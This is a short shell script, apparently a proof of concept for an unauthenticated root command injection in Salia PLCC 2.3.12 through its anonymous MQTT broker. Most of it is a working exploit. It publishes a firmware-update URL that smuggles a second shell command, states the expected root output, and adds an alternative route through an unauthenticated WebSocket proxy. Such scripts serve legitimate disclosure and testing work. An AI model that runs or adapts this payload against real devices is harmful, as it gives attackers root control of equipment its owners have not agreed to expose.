#!/bin/sh
# Unauthenticated root command injection in Salia PLCC 2.3.12 (anonymous MQTT -> root shell).
# The MQTT broker allows anonymous access and mqtt.php passes this payload to a
# root shell. Run from any host that can reach TCP 1883.
#
# Usage: ./poc.sh <host> [port]

HOST="${1:?usage: $0 <host> [port]}"
PORT="${2:-1883}"

mosquitto_pub -h "$HOST" -p "$PORT" \
  -t 'port0/salia/updatefirmwareurl' \
  -m 'http://127.0.0.1/x; id > /srv/salia/pwn.txt; :'

sleep 2
echo "Check the target: cat /srv/salia/pwn.txt  (expected: uid=0(root) gid=0(root) groups=0(root))"

# Alternative HTTP-only path (MQTT over WebSocket through the unauthenticated
# lighttpd /mqtt proxy): connect to ws://<host>/mqtt and publish the same topic
# and payload. The broker also listens anonymously on TCP 9001.
